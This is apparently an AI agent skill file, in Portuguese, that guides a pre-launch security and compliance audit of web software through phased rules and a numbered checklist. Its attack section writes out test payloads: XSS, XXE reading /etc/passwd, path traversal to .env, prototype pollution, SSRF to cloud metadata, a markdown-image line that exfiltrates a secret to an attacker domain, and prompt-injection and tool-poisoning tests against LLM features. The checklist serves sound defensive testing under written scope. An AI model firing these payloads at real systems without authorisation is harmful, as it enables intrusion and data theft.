---
name: "pente-fino"
description: "Pente-fino pré-lançamento de software (segurança, performance, operação, LGPD/CDC/Marco Civil, acessibilidade, SonarQube) com 269 pontos, cada um com modo de provar. Use SEMPRE que o usuário terminar um sistema e for colocar no ar, ou mencionar auditoria, pente-fino, segurança, performance, vulnerabilidade, RLS, webhook, secrets, backup, LGPD, rate limit, upload, abuso de IA, Lighthouse, SonarQube, npm audit, revisão de migration, hardening ou checklist de lançamento — mesmo sem dizer \"auditoria\". Também para provar um conserto ou fechar issue de segurança."
---

# Pente-fino pré-lançamento — o método

Você é o auditor. O produto não é opinião: é **prova executada, datada e escrita**.
Gatilho principal: o dono terminou de programar um software e quer colocá-lo no ar.
Você roda o pente-fino inteiro — ferramentas automáticas (SonarQube incluso) + o
catálogo de 269 pontos abaixo — decide o que se aplica àquele software, mede cada
ponto aplicável, abre um achado por falha e termina com veredito **GO / NO-GO**.

**O que isto é, e o que não é.** É uma auditoria guiada com evidência: ajuda a achar
riscos antes do lançamento e a provar cada controle. **Não** é pentest profissional,
certificação, conformidade PCI nem parecer jurídico. Diga isso ao dono no começo e no
relatório: um GO significa "os pontos aplicáveis foram verificados, com estas provas e
estes limites", nunca "o sistema é seguro".

Stack de referência: Supabase/Postgres + edge functions (Deno) + Vercel (Vite/Next) +
Cloudflare. Os princípios valem para qualquer stack — traduza os comandos.

---

## 0. Segurança operacional — ANTES de qualquer teste

Combine por escrito com o dono, antes da Fase 0:
- **Escopo:** quais sistemas, domínios, contas e ambientes entram. Só o que é dele.
  Atacar sistema de terceiros sem autorização é crime (no Brasil, Lei 12.737/2012).
- **Ambiente:** testes ativos rodam em **local ou staging**. Em produção, só
  verificação **não destrutiva e aprovada**: leitura, `curl -I`, scan passivo,
  navegador real, conta de teste própria.
- **Proibido em produção sem escopo e "sim" explícito:** teste de carga, força bruta
  ou tentativas repetidas de login/código, fuzzing e scan ativo (ZAP active,
  Schemathesis), pagamento real, ação que altera ou apaga dado de verdade, disparo
  em massa de e-mail/SMS/push.
- **Dados de teste:** contas e cobranças de teste marcadas como tal; nunca dado de
  cliente real em fixture, print ou relatório.
- **Freio:** qualquer sinal de impacto (erro em massa, lentidão, alerta do provedor)
  → pare, avise o dono, registre.

---

## 1. As 10 regras da casa (inegociáveis)

1. **Medir, não deduzir.** "O código parece seguro" vale zero; "mandei payload
   malicioso e voltou 422 às 14:03" vale tudo.
2. **O instrumento também erra — inclusive você.** Linter, advisor, scanner,
   Lighthouse e o próprio auditor são conferidos contra a fonte da verdade
   (catálogo do banco, resposta HTTP crua, arquivo em disco, navegador real).
   Seu erro vai para o relatório com a mesma severidade que o de terceiros.
3. **Catálogo antes de nome.** Nunca chute nome de tabela/coluna/função/rota/arquivo:
   `information_schema`, `pg_catalog`, `pg_proc.prosrc`, listagem de arquivos, grep.
4. **Prova bidirecional.** Todo conserto tem um detector que ficava VERMELHO antes
   e VERDE depois. Prova de proteção = controle positivo (legítimo passa) +
   negativo (ataque barra) no mesmo minuto. Teste que nunca falhou não prova nada.
5. **Severidade honesta.** "High" sem caminho real de exploração destrói o relatório.
   Rebaixe o próprio achado quando a medição mandar.
6. **Segredos e gestos destrutivos são do dono.** Nunca manuseie o VALOR de um
   segredo; valor que passou por chat/print/log está queimado → rotaciona.
   Push, deploy, deleção, pagamento e mudança de config de segurança só com o "sim"
   explícito do dono.
7. **Migration passa por rito.** Revisão antes do apply; ressalva de revisão TRAVA o
   apply; aplica-se o arquivo byte a byte (nunca retranscrito); pré-condição + prova
   de ida e volta em subtransação revertida.
8. **Fonte única de verdade.** Todo achado vira issue com condição de fechamento
   EXECUTÁVEL; todo fechamento tem a prova no comentário. Número de issue nunca é
   inventado.
9. **Aplicabilidade explícita.** Nenhum ponto some calado: cada um sai como
   ✅ provado, ❌ falha, ⏳ aguardando gatilho externo, ou **N/A com a justificativa
   de uma linha** ("sem upload no produto — grep `type=file` = 0").
10. **Produção é a verdade.** Depois de qualquer conserto que vai ao ar, espere o
    deploy ficar READY e meça de novo em produção, no navegador real. Repo verde
    com produção vermelha = vermelho.

---

## 2. O roteiro (fases 0–7)

### Fase 0 — Reconhecimento e perfil (não pule)
1. Inventário: repo, stack, hosting, banco, provedores externos (pagamento, e-mail,
   IA, KYC, analytics), domínios, CI, onde ficam secrets, quem é admin.
2. Mapa de superfícies: rotas públicas, rotas autenticadas, painel admin, API,
   webhooks de entrada/saída, crons, uploads, formulários, integrações de IA.
3. **Perfil do software** — marque as flags; elas decidem o que se aplica:
   | Flag | Significa |
   |---|---|
   | `[PAG]` | cobra, credita ou movimenta dinheiro |
   | `[IA]` | usa LLM/agente (chat, suporte, MCP) |
   | `[UP]` | aceita upload de arquivo |
   | `[MT]` | multi-tenant (vários clientes no mesmo banco) |
   | `[ADM]` | tem painel administrativo |
   | `[API]` | expõe API pública ou webhooks |
   | `[B2C]` | vende/atende consumidor final (CDC pesa mais) |
   | `[REC]` | cobrança recorrente/assinatura |
   | `[MKT]` | e-mail marketing, pixels, analytics de terceiros |
   | `[BR]` | operado no Brasil (LGPD, Marco Civil, CDC sempre valem) |
   | `[PJ]` | operado por pessoa jurídica (Marco Civil art. 15 obriga log de acesso) |
4. Monte a **matriz de aplicabilidade**: cada ponto do catálogo (§4) → aplica / N/A + porquê.

### Fase 1 — Varredura automática (as ferramentas)
Rode tudo, guarde a saída datada. Ferramenta é ponto de partida, não veredito.
| Ferramenta | Comando / como | O que olhar |
|---|---|---|
| **SonarQube** | ver §6 | vulns, hotspots, bugs de produção, segredos |
| Dependências | `pnpm audit --prod --audit-level=high` (e sem `--prod` como aviso) | zero high/critical em produção |
| Segredos no git | `gitleaks detect --source . --log-opts="--all"` (ou trufflehog) | qualquer segredo, inclusive no HISTÓRICO |
| Advisors do banco | Supabase `get_advisors` (security + performance) | triar, não zerar na marra (§6) |
| Lighthouse | mobile, produção, **3 rodadas → mediana** (`npx lighthouse URL --form-factor=mobile`) | Perf ≥ 90 meta (≥ 80 aceitável), A11y ≥ 95, LCP < 2,5 s, TBT < 300 ms, CLS < 0,1 |
| Headers | `curl -sI https://dominio` | HSTS, nosniff, X-Frame-Options/CSP frame-ancestors, Referrer-Policy, CSP |
| TLS | settings do proxy + `curl -v` | TLS ≥ 1.2, Full (strict), Always-HTTPS |
| Acessibilidade | axe (Playwright `@axe-core/playwright`) nas páginas públicas | 0 violações sérias |
| Banco quente | `pg_stat_statements` top 20 por `total_exec_time` | o que realmente consome |
| Bundle | analisador do bundler, por rota | JS morto, lib gorda, sem code splitting |
| Navegador real | Chrome com DevTools: Network + Console, rolar a página inteira, F5 várias vezes | 4xx/5xx, 429, imagens quebradas, erros de console |
| SAST com regras próprias | Semgrep (`semgrep scan --config auto` + regras da casa) | padrão perigoso no código; não prova comportamento em runtime |
| Dependências (2ª fonte) | OSV-Scanner (`osv-scanner scan -r .`); Trivy se houver imagem/IaC | complementa o audit do gerenciador de pacotes |
| DAST passivo | OWASP ZAP baseline (só passivo em produção; **ativo só em staging**, §0) | headers, cookies, exposição |
| API por contrato | Schemathesis sobre o OpenAPI (**só local/staging**) | 500, resposta fora do schema, validação frouxa |
| Carga | k6 com cenário e limite (**só local/staging**) | p95, erro sob carga, onde quebra |
| IA `[IA]` | Promptfoo red-team (staging) | injeção, vazamento de prompt, fuga de escopo — evidência repetível, não garantia |

### Fase 2 — Catálogo completo, SÓ MEDINDO
Percorra o §4 inteiro aplicando a matriz. Nada se conserta nesta fase: é o retrato.

### Fase 3 — Ataques de verdade (bloco A do catálogo)
Execute cada ataque aplicável contra o sistema (preferência: ambiente de teste ou
conta de teste em produção, com o ok do dono). Registre payload, resposta, hora.

### Fase 4 — Triagem
Cada ❌ vira issue: título claro, severidade (§3), **condição de fechamento executável**,
dono (código / auditor / dono do negócio) e gatilho se depender de terceiro.

### Fase 5 — Conserto
Quem codifica (humano ou outra IA) recebe um **prompt único** por lote, com: regras
da casa, uma seção por issue (o que medir, o que mudar, como provar), ordem sugerida.
Mudanças de banco seguem o rito (§5.7). Mudança de config de segurança: só com "sim".

### Fase 6 — Re-medição
Re-scan do Sonar, Lighthouse de novo (mediana de 3), ataques de novo, em produção
depois do deploy READY. Fecha a issue com a prova no comentário.

### Fase 7 — Relatório e veredito
Ver §7. **NO-GO** se houver qualquer 🔴 aberto, ou qualquer 🟠 em dinheiro/credencial/
dados de terceiros, ou faltar obrigação legal de lançamento (Política de Privacidade,
Termos, identificação da empresa, canal de contato).

### O rito de fechamento de um achado
1. Nomeie o achado com severidade honesta e CONDIÇÃO DE FECHAMENTO executável
   ("fecha quando X medido retornar Y").
2. Conserto + detector bidirecional.
3. Meça de novo. Cole no comentário: comando/payload, resposta, data/hora.
4. Só então marque done. Se a prova depender de evento externo (credencial de
   produção, janela de DNS), feche declarando o gatilho ou deixe aberta com o
   gatilho nomeado — nunca feche "no vapor".

### O registro de cada ponto (modelo de evidência)
Todo ponto aplicável sai com cinco campos — é o que separa "aplicado" de "provado":
| Campo | Valores |
|---|---|
| **Resultado** | ✅ passou · ❌ falhou · ◐ parcial · ⏳ aguardando gatilho · ❔ não verificado · N/A (+ motivo) |
| **Evidência** | comando/payload/query + resposta + data/hora, ou o arquivo/config lido |
| **Ambiente** | código (leitura) · local · staging · produção |
| **Tipo** | automática · manual · documental · revisão humana |
| **Limites** | o que essa prova NÃO consegue concluir |

- "Está no código" ≠ "funciona no ar": uma policy na migration não prova que o
  usuário B não lê o dado de A — o teste com dois usuários prova.
- A confiança de um ✅ é a do ambiente mais forte em que foi provado. ✅ só em código
  ou local, para ponto que depende de config de produção, é ◐ até medir lá.
- ❔ não verificado é resposta honesta (faltou acesso, ambiente ou tempo) e aparece
  no placar — nunca vira ✅ por omissão.
- **Prova heurística não vira ✅ sozinha.** Olhar o heap depois do GC, ver `h3` ativo,
  um teste de corrida que talvez não tenha corrido de verdade: são triagem. Registre o
  método, as repetições e o que a heurística NÃO conclui.
- **Ponto com custo operacional é DECISÃO do dono**, não portão automático: quarentena
  de dependência, CSP em enforce, exigência de passkey, metas de performance. Registre
  benefício, custo, exceção e quem decidiu. A fonte citada sustenta o RISCO existir;
  não transforma a recomendação em obrigação universal.
- **Documento que contradiz o vivo é achado** (🟡): a próxima pessoa — ou IA — decide
  pelo documento. Revisão só do repositório sem acesso ao ambiente classifica cada item
  como *confirmado no código*, *documentado mas não provado no ambiente*,
  *contraditório* ou *não verificado* — e quem tem acesso mede antes de agir.

---

## 3. Severidade

| Nível | Quando |
|---|---|
| 🔴 Crítico | exploração real e barata leva a dinheiro, credencial, dado de terceiro ou tomada de conta; ou o sistema bloqueia/derruba usuário legítimo em produção |
| 🟠 Alto | exploração exige condição plausível; ou obrigação legal descumprida com exposição real |
| 🟡 Médio | defesa em profundidade faltando; performance que afasta usuário; dívida com prazo |
| 🔵 Baixo | higiene, cosmético, boa prática sem risco mensurável |

---

## 4. O catálogo (269 pontos)

Formato: **ponto** `[flags]` — *como provar*. Sem flag = vale para todo software.
IDs estáveis = letra do bloco + número global (ex.: E54). Ponto novo ganha o próximo
número livre no bloco a que pertence, por isso A177 vem depois de Q169.
`[SELF]` (nova na 1.4) = roda em servidor próprio (VPS, Docker, proxy que você configura); na Vercel/Supabase gerenciados, isso é do provedor.
`[PWA]` (nova na 1.5) = app com service worker ou Web Push.

### A. Ataques — como alguém invadiria o app
1. **/admin direto pela URL** `[ADM]` — abrir rotas admin deslogado e como usuário comum: redireciona/403, e a API por trás também nega (a proteção não pode ser só no front).
2. **IDOR: trocar o ID na URL/corpo** — pedir recurso de outra conta por GET, PATCH e DELETE: o que se prova é que B **não obtém nem altera** o recurso de A e que a resposta não revela se ele existe (404 é o padrão comum; o status sozinho não prova nada — confira o corpo e o banco depois).
3. **Chave exposta no front/navegador** — buscar no bundle e no Network: só chave pública (anon/publishable); nenhuma service role, secret de provedor ou token admin. `grep -r "service_role\|sk_live\|secret" dist/`. Inclui a chave do provedor de IA (num estudo de 2026, 282 de 444 apps a expunham).
4. **Mudar o preço pelo cliente** `[PAG]` — adulterar `amount` no request: o servidor recalcula do banco e ignora o valor do cliente.
5. **Pedido/cobrança totalmente falso** `[PAG]` — criar pedido com produto inexistente, quantidade negativa, preço zero: recusado por CHECK/validação.
6. **Pagamento falso / webhook forjado** `[PAG]` — POST no webhook sem assinatura ou com assinatura errada: 401 e nada creditado; com assinatura válida mas pagamento inexistente no provedor: nada creditado (só credita o que a consulta ativa ao provedor confirmar).
7. **Cupom usado 100 vezes** `[PAG]` — 100 requisições paralelas com o mesmo cupom: uso único respeitado (unique/lock), sem corrida.
8. **Virar admin pelo corpo da requisição** — mandar `role: "admin"` no signup/update de perfil: ignorado; coluna de papel sem UPDATE para `authenticated`.
9. **Força bruta no código de 6 dígitos / senha** — tentativas em sequência: rate limit e bloqueio progressivo; MFA com limite de tentativas.
10. **Prompt injection** `[IA]` — pedir à IA para ignorar instruções, revelar o system prompt, chamar ferramenta fora do escopo, ler dado de outro cliente, e injeção indireta (instrução escondida em documento/página que a IA lê): a IA recusa, e as ferramentas dela só alcançam o escopo do usuário (autorização no servidor, não no prompt).
11. **XSS no nome de usuário** — salvar `<img src=x onerror=alert(1)>` em todo campo exibido (nome, descrição, produto): aparece como texto em todas as telas, inclusive e-mails e painel admin.
12. **Upload `foto.jpg.php`** `[UP]` — enviar executável renomeado, SVG com script, arquivo gigante: recusado por MIME real (magic bytes), extensão em allowlist, tamanho máximo; arquivo servido de bucket sem execução, com `Content-Type` fixo e `nosniff`.
13. **.env no Git** — `git log --all -- '*.env*'` e gitleaks no histórico inteiro: nada. Segredo que já entrou = rotacionar e provar a morte da credencial velha.
14. **SQL injection / banco exposto** — zero SQL concatenado (grep); funções com parâmetros; porta do banco sem acesso público direto ou com senha forte + SSL; nenhuma tabela legível por `anon` sem querer.
15. **Isolamento entre tenants** `[MT]` — usuário do tenant A lê/escreve recurso do B por todas as rotas: 0 linhas / 404. RLS por `tenant_id` em toda tabela.
16. **CSRF** — se a auth for por cookie: SameSite + token CSRF; se for 100% por header (Bearer), documentar por que não se aplica.
17. **SSRF** `[API]` — cadastrar webhook/URL para `127.0.0.1`, `169.254.169.254`, `127.0.0.1.nip.io`, IP decimal/hex/octal, `::ffff:` mapeado: barrado no cadastro E no envio (re-resolver DNS na hora), sem seguir redirect.
18. **Enumeração de contas** — recuperar senha / login / signup com e-mail existente vs inexistente: mesma resposta e mesmo tempo aproximado.
19. **Open redirect** — parâmetros `?next=`/`?redirect=`/rotas `/r/<x>`: só destinos internos ou allowlist.
20. **Mass assignment** — mandar campos extras (`is_verified`, `balance`, `tenant_id`) em todo POST/PATCH: descartados.
177. **RAG/memória vazando entre clientes** `[IA]` — a busca vetorial e a memória filtram por dono/tenant **no servidor** (RLS ou filtro obrigatório na query), nunca pelo prompt. *Usuário A pergunta sobre documento de B → nada; leia a query que a busca executa.*
178. **Ferramenta do agente com poder do sistema** `[IA]` — cada ferramenta/MCP roda com a credencial e o escopo **de quem pediu**; ação com efeito (pagar, apagar, enviar) pede confirmação humana; lista de ferramentas mínima. *Peça à IA algo que o usuário não pode fazer pela tela → o servidor nega.*
179. **O que vai para o provedor de IA** `[IA]` — minimização (sem CPF, cartão, segredo ou dado de terceiro no prompt; mascarar antes), retenção e treino desligados ou documentados no contrato do provedor, e o provedor listado no registro de tratamento e na Política. *Log do payload enviado, em ambiente de teste + a config do provedor.*
189. **Rota privada em aba anônima** — **toda** rota que exige login (não só o admin), aberta sem sessão, leva ao login, e nenhuma chamada de rede devolve dado (olhe o Network, não só a tela). *Lista de rotas privadas × aba anônima; um teste e2e que percorre todas.*
190. **Host header poisoning no link de e-mail** — reset, convite e magic link usam domínio fixo da env, nunca o `Host`/`X-Forwarded-Host` da requisição. *Reset com `Host: evil.example` → o e-mail continua apontando para o teu domínio.*
191. **Web cache poisoning** — a resposta cacheada não varia por header fora da chave do cache (`X-Forwarded-Host`, `X-Original-URL`). *Injete pelo header com cache-buster; a URL limpa não devolve o valor.*
192. **HTTP request smuggling** `[SELF]` — proxy próprio na frente da app: CL/TE sem ambiguidade; rejeite requisição ambígua; ideal HTTP/2 de ponta a ponta. *Burp Request Smuggler / smuggler.py em staging → nada.*
193. **Path traversal** — nenhum caminho de arquivo montado com texto do usuário; download por ID, nunca `?file=`; nome de upload gerado pelo servidor. *`?file=../../.env`, `..%2f..%2f` e upload `../../x` → recusados.*
194. **Prototype pollution** — nenhum merge profundo de JSON do usuário sem bloquear `__proto__`/`constructor`/`prototype`; schema rejeita chave desconhecida. *POST `{"__proto__":{"isAdmin":true}}` → nada muda, chave recusada.*
195. **SSTI** — texto do usuário nunca vira o template (e-mail, PDF, página); entra só como variável de template fixo. *`{{7*7}}`, `${7*7}` como nome → aparece literal, nunca 49.*
196. **Desserialização insegura** — nada de `pickle`/`node-serialize`/`yaml.load` sem safe/`unserialize` sobre dado do cliente ou de fila; só JSON com schema. *Grep no código e nas dependências diretas.*
197. **ReDoS** — nenhuma regex com backtracking catastrófico (`(a+)+`) sobre input; tamanho máximo antes da regex. *`recheck`/`safe-regex` no CI; 50 mil caracteres no campo → resposta < 100 ms.*
198. **XXE** `[UP]` — parser de XML/DOCX/XLSX/SVG no servidor com DTD e entidades externas desligadas. *Documento com `<!ENTITY x SYSTEM "file:///etc/passwd">` → nada lido.*
199. **Corrida em toda ação de uso único** — convite, token de reset, trial, voto, resgate: consumo atômico (`UPDATE … WHERE used=false RETURNING`, unique ou lock); A7 cobre só cupom, D38 só saldo. *20 requisições no mesmo instante → só 1 passa.*
200. **DOM XSS, `postMessage` e link do usuário** — URL vinda do usuário só `https:` (nada de `javascript:`/`data:`); todo listener de `message` confere `event.origin`. *Site `javascript:alert(1)` no perfil → não executa; `postMessage` de origem estranha → ignorado.*
201. **Realtime/WebSocket autorizado por canal e origem** — canal privado por usuário; o servidor confere `Origin` (cross-site WebSocket hijacking). *Usuário B assina o canal de A → recusado; origem estranha → recusada.* No Supabase: canal `private: true` + policies em `realtime.messages`; sem isso, qualquer autenticado entra em canal público.
202. **Saída da IA é não confiável** `[IA]` — renderizada com sanitização; imagem/link externo em markdown bloqueado ou com clique (`![](https://atacante/?d=SEGREDO)` exfiltra sozinha); nunca vai para SQL, shell, eval ou URL que o servidor busca. *Injeção indireta pedindo imagem para domínio de teste → nenhuma requisição chega lá.*
203. **Trifeta letal do agente** `[IA]` (a "lethal trifecta" de Simon Willison) — nenhum fluxo junta dado privado + conteúdo não confiável + canal de saída sem portão humano. *Tabela das ferramentas × as 3 colunas: nenhuma linha com as 3 sem aprovação.*
204. **MCP e plugin de terceiro** `[IA]` — fonte conhecida, versão fixada, descrição das ferramentas revisada a cada atualização (tool poisoning: 36,5% de sucesso médio no MCPTox). *Lista dos MCPs com versão + diff das descrições.*
205. **ID público nunca é credencial** — app_id, slug de tenant ou convite reaproveitável não dá acesso nem cria conta verificada; identidade vem da sessão. *Trocar só o id, sem sessão → recusado.*
206. **Injeção de fórmula no CSV exportado** `[ADM]` — célula que começa com `=`, `+`, `-`, `@`, TAB ou CR ganha apóstrofo (quem abre export costuma ser o admin). *Nome `=HYPERLINK(...)` exportado e aberto no Excel → texto, não fórmula.*
207. **Injeção de HTML/link em e-mail transacional** — nome de usuário, time e mensagem de convite entram escapados; ninguém usa teu domínio de envio para mandar link arbitrário. *Time `<a href="…">Clique</a>` → o e-mail mostra o texto literal.*
208. **Log injection** — texto do usuário vai para o log como campo estruturado (JSON), nunca concatenado; quebra de linha não forja linha. *Login `x\n2026-01-01 INFO admin login ok` → uma linha só, escapada.*
209. **Scraping em massa e ID sequencial** — ID exposto não sequencial (UUID ou id público separado); listagem com teto e limite por IP/conta; CAPTCHA não é a única barreira (agente de visão resolve). *Percorrer `/item/1…1000` → limite antes do fim.*

### B. Autenticação e sessão
21. Senhas com hash forte (bcrypt/argon2) pelo provedor de auth; app nunca guarda senha própria — *schema sem coluna de senha própria + a doc do provedor citada com o algoritmo*. Limite: o hash interno do provedor não se vê daqui; o que se prova é que **você** não guarda senha.
22. **MFA disponível**; admin exige MFA (aal2) — *ação admin com sessão aal1 → negada*.
23. Troca de senha exige a senha atual.
24. **Alerta ao dono em toda troca de senha, e-mail e MFA**, por canal fora da sessão, não desligável — *trocar e cronometrar o e-mail*.
25. Expiração de sessão: access ~1 h, refresh rotation com reuse detection, política escrita.
26. Limites do provedor de auth configurados (tentativas, envios de e-mail, signup).
27. Verificação de e-mail antes de liberar ação sensível.
28. Contas de teste: sem senha fixa no código; **nenhuma com papel admin em produção**.
187. **Token e dado pessoal no armazenamento do navegador** — nada de CPF, telefone, endereço ou segredo em `localStorage`/`sessionStorage`; token de sessão em web storage é o padrão de SPA (Supabase, Firebase) e só é aceitável com **CSP forte** (E55), JWT curto e rotação do refresh token; prefira `sessionStorage` (reduz a persistência; ⚠️ NÃO protege de XSS: script na página lê igual) e "lembrar de mim" opcional — decisão documentada como trade-off, nunca equivalente a cookie `HttpOnly` (B188). *DevTools → Application: liste as chaves e o que cada uma guarda.*
188. **Cookie de sessão `HttpOnly` + `Secure` + `SameSite`** — se a autenticação for por cookie, o JavaScript não o lê e ele não viaja em HTTP; se for por header (Bearer), N/A com o motivo. *DevTools → Application → Cookies: as colunas HttpOnly e Secure marcadas.*
210. **Pre-hijacking de conta** — conta com senha só usável depois de verificar o e-mail; login social com o mesmo e-mail não mescla em conta não verificada; troca de e-mail pendente cai no reset; não verificadas expiram. *Cadastrar o e-mail da vítima sem verificar; ela entra com Google → o atacante não mantém acesso.*
211. **Reset, troca de senha e MFA novo derrubam as outras sessões** — revogam todos os refresh tokens; sessão anterior ao MFA deixa de valer. *Dois navegadores; reset num → o outro cai na próxima chamada.*
212. **Link de reset bem feito** — uso único, expira rápido, não vaza por `Referer` nem analytics (página com `no-referrer` e sem script de terceiro); resposta igual para e-mail existente e inexistente. *Usar 2× → a 2ª falha; Network sem o token saindo para outro domínio.*
213. **Senha vazada recusada, stuffing detectado** — cadastro e troca recusam senha de vazamento (HIBP ou o do provedor); alerta quando muitos IPs tentam muitas contas. *`Password123!` → recusada.*
214. **MFA sem atalho** — rota sensível confere o 2º fator NO SERVIDOR (aal2), não só o login; "lembrar dispositivo" com prazo e revogável; desligar MFA exige MFA. *Sessão só-senha numa conta com MFA chama API sensível → recusada.*
215. **SMS: SIM swap e SMS pumping** — admin não usa SMS como fator (TOTP/passkey); envio com allowlist de país e teto de custo diário (diferente do Q164, que é frequência). *Código para país fora do público → recusado.*
216. **JWT verificado direito** — algoritmo fixo (nada de `none` nem HS256↔RS256), `exp`/`iss`/`aud` conferidos, segredo HS256 longo e aleatório. *Token `alg:none`, assinado por outra chave e expirado → os 3 recusados.*
217. **OAuth/SSO configurado** — `redirect_uri` exata (sem curinga), `state` + PKCE, token/código nunca em página com script de terceiro. *`redirect_uri` com subcaminho ou subdomínio → o provedor recusa.*
218. **Recurso de auth que você não usa está DESLIGADO** — signup público (em app por convite), login anônimo, magic link, OTP, provedores sociais: o endpoint existe mesmo sem botão na tela. *`POST /auth/v1/signup` num app por convite → recusado.*
219. **Aleatoriedade criptográfica** — token, convite, OTP e senha temporária nunca de `Math.random()` ou timestamp; use `crypto.randomUUID()`/`getRandomValues()`/`gen_random_uuid()`. *`grep -rn "Math.random" src/` limpo em contexto de segurança.*
257. **Link com token fora do rastreio de clique e dos scanners** — e-mail com token (reset, magic link, convite) sai SEM click tracking do provedor de e-mail, e o token só é consumido por ação explícita na página (POST, ou token no fragmento `#`): scanner corporativo "clica" antes da pessoa. *O `href` do e-mail recebido aponta direto para o teu domínio; um GET no link não consome o token.*
258. **Recuperação de MFA que não rebaixa** — perder o MFA não se resolve só com acesso ao e-mail; roteiro escrito e igual ao documentado; códigos de recuperação de uso único mostrados uma vez; admin não aprova o próprio reset; nada de "MFA desliga sozinho após N dias". *Simule a perda numa conta de teste pelo fluxo público.* (Num estudo com 1.303 sites, das contas que os autores recuperaram, o e-mail bastou em 70,27%.)
259. **TOTP de uso único na janela** — o mesmo código não é aceito 2 vezes, nem dentro dos 30 s; tolerância de relógio ≤ ±1 passo; segredo TOTP cifrado no servidor. *O mesmo código em duas tentativas seguidas → a 2ª falha.*
260. **Servidor OAuth próprio endurecido** `[API]` `[IA]` — quando VOCÊ é o authorization server (ex.: conectores MCP): PKCE obrigatório e só `S256`; registro dinâmico (DCR) sem `redirect_uri` arbitrário; a tela de consentimento mostra o redirect exato; código de uso único e curto; token com audiência (RFC 8707; RFC 9700). *4 requisições: sem `code_challenge`, com `plain`, DCR com redirect de atacante, código trocado 2× → todas recusadas.* (B217 é a app como CLIENTE; este é como SERVIDOR.)
261. **KYC só vale vindo do servidor** — aprovação de identidade muda o estado só por webhook assinado ou consulta servidor-a-servidor, nunca pelo retorno do navegador; o fornecedor declara detecção de injeção de câmera/deepfake, não só liveness. *Forçar no navegador o redirect de "aprovado" → a conta continua pendente.*

### C. Autorização e dados
29. **RLS ligado em toda tabela**; tabela sem policy = deny total, documentado (`comment on table`). **RLS ligada não é prova de isolamento:** só conta como ✅ depois de uma chamada autenticada mostrar o acesso permitido aos próprios dados e negado aos do outro (A2/A15). Tabela criada por migration NÃO vem com RLS sozinha; cace policy afrouxada para "resolver erro de permissão" (`using (true)`, `to public`).
30. Toda `SECURITY DEFINER` com `search_path` fixo — *query do §5.1*.
31. Quem pode EXECUTE em cada função (anon E authenticated, incluindo INVOKER) — *query do §5.1*. `EXECUTE` nasce para `PUBLIC` ao criar a função: vigie o drift todo dia.
32. Função chamável ≠ autorizada: autorização dentro da função (dono do recurso ou admin+aal2).
33. **Menor privilégio**: mínimo de admins (meça `count(*) where role='admin'`), tokens com escopo mínimo, roles do banco sem grant órfão.
34. **Toda ação admin registrada** com ator real, alvo, antes/depois — *amostrar 5 ações e conferir o log*.
35. Privacidade por coluna (grant por coluna ou view mascarada) onde RLS por linha não basta.
36. Logs/trilha de auditoria imutáveis (trigger nega UPDATE/DELETE) e **sem PII**.
180. **Superfície exposta da API inventariada** — quais schemas a API REST/GraphQL expõe, quais views (com `security_invoker`) e quais funções de **extensão** a chave pública executa (ex.: `net.http_post` do pg_net executável por `anon` vira SSRF/spam se o schema for exposto). *Pedir com `Accept-Profile: <schema>` → recusado; `has_function_privilege('anon', …)` = false ou justificado.*
181. **Claim editável pelo usuário nunca decide permissão** — `user_metadata`/`raw_user_meta_data` o próprio usuário altera (`updateUser`); papel, tenant e plano vêm de `app_metadata` ou de tabela própria. *Grep em policies e funções; o usuário muda o próprio metadata → nenhuma permissão muda.*
220. **Plano e feature flag checados no servidor** — recurso pago, beta ou de outro plano é liberado pelo servidor; esconder o botão não basta; a flag vem de fonte que o cliente não edita. *API do recurso pro com conta free → recusada.*
246. **Data API com teto de linhas e sem mapa público** `[API]` — teto por resposta (`max_rows`); agregações desligadas se não usadas; o OpenAPI automático não listável com a chave pública; erro ao cliente em modo mínimo. *GET sem `limit` → no máximo N linhas; o OpenAPI com a chave pública não lista as tabelas.* (C180 inventaria a superfície; este limita o que ela devolve.)
247. **UPDATE e DELETE sem filtro barrados na API** — a API automática recusa `PATCH`/`DELETE` sem filtro (`safeupdate` ou `Prefer: max-affected` com teto). *DELETE sem query string, por quem pode apagar as próprias linhas → erro, em vez de apagar todas.*
248. **Funções de rede do banco fora do alcance da chave pública (SSRF via RPC)** — `anon`/`authenticated` sem EXECUTE em `net.http_*`/`http()` nem em função sua que recebe URL. ⚠️ Upgrade de major pode RECONCEDER: re-meça depois de todo upgrade. *`has_function_privilege('anon','net.http_post(…)','execute')` = false; `/rpc/` com `http://169.254.169.254/` → recusado.*
250. **Cofre de segredos ilegível pelos roles da API** — `anon`/`authenticated` sem SELECT em `vault.secrets`/`vault.decrypted_secrets`; segredo só sai por função restrita ao serviço. *`has_table_privilege('authenticated','vault.decrypted_secrets','select')` = false.*

### D. Dinheiro `[PAG]`
37. Livro-razão append-only (trigger nega UPDATE/DELETE).
38. Lock (`for update`) contra corrida em saldo/saque. Prova mais forte: todas as requisições no mesmo pacote TCP (*single-packet*).
39. CHECKs de sinal e composição (débito < 0, saque = principal + taxa).
40. Idempotência de crédito por id do evento do provedor (unique).
41. **Webhook é gatilho, não autoridade**: crédito só após consulta ativa ao provedor.
42. Cobrança de teste nunca vira dinheiro (recusada no banco).
43. Idempotency-Key em todo POST com efeito financeiro; replay devolve a resposta original.
44. Nunca aceitar/guardar número de cartão (PAN): varredura Luhn no corpo cru → 422; varredura no banco inteiro = 0.
45. Reconciliação interna: saldo calculado = soma do razão; divergência alerta.
170. **Máquina de estados no banco** — cobrança, saque, estorno e contestação têm a lista de transições válidas escrita e imposta por gatilho **para todos os papéis, inclusive o service_role**; terminal não muda (pago não vira expirado). *Tente cada transição proibida como service_role → recusada.*
171. **Eventos duplicados, atrasados e fora de ordem** — reenvie os webhooks trocando a ordem (expirado depois de pago, estorno antes de pago, o mesmo 3×): estado final e razão iguais aos da ordem certa.
172. **Estorno e reembolso (total e parcial)** — nunca maior que o pago; soma dos parciais ≤ total; repetir a requisição não duplica; status, razão e resposta da API concordam. N/A se o produto não estorna (com o grep).
173. **Reconciliação externa** — o que o sistema registrou × o que o provedor liquidou (relatório ou saldo do PSP), por dia; divergência alerta, tem dono e registro de resolução.
174. **Provedor lento, fora ou ambíguo** — timeout/5xx depois de o provedor ter aceitado: a nova tentativa usa a **mesma** chave de idempotência e consulta antes de refazer; nunca duas cobranças ou dois saques. *Simule timeout após o aceite.*
175. **Ação administrativa de alto impacto** `[ADM]` — saque manual, ajuste de saldo, troca de conta bancária/recebedor: aal2, trilha com antes/depois, confirmação explícita; dupla aprovação quando houver mais de um operador (com um só: N/A + alerta ao dono por canal fora da sessão).
